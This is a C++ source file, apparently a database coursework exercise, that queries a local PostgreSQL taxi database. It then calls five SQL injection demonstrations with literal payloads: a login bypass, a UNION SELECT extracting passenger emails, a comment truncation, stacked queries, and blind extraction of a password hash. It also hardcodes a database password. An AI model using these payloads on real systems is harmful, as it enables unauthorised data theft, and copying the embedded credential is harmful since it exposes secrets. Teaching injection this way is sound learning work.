#include <iostream>
#include "database.hpp"
#include "queries.hpp"

int main() {
    try {
        // Подключение к PostgreSQL
        TaxiDB::Database db("host=localhost port=5432 dbname=taxi_db user=danilglock18 password=Marcusra9.");
        
        std::cout << "=== БАЗА ДАННЫХ ТАКСИ ===\n\n";
        
        // 5 обычных запросов
        TaxiDB::query1_TopDrivers(db);
        TaxiDB::query2_DistrictStats(db);
        TaxiDB::query3_HighPaying(db);
        TaxiDB::query4_DriverWorkload(db);
        TaxiDB::query5_BusinessDrivers(db);
        
        // 5 SQL-инъекций
        TaxiDB::injection1_OrBypass(db, "admin", "' OR '1'='1");
        TaxiDB::injection2_Union(db, "1 UNION SELECT passenger_id::text, full_name || ' ' || email FROM passengers");
        TaxiDB::injection3_Comment(db, "1 --");
        TaxiDB::injection4_Stacked(db, "'; SELECT * FROM drivers; --");
        TaxiDB::injection5_Blind(db, "1 AND (SELECT SUBSTRING(password_hash,1,1) FROM drivers WHERE driver_id=1)='h'");
        
    } catch (const std::exception& e) {
        std::cerr << "Error: " << e.what() << std::endl;
        return 1;
    }
    
    return 0;
}
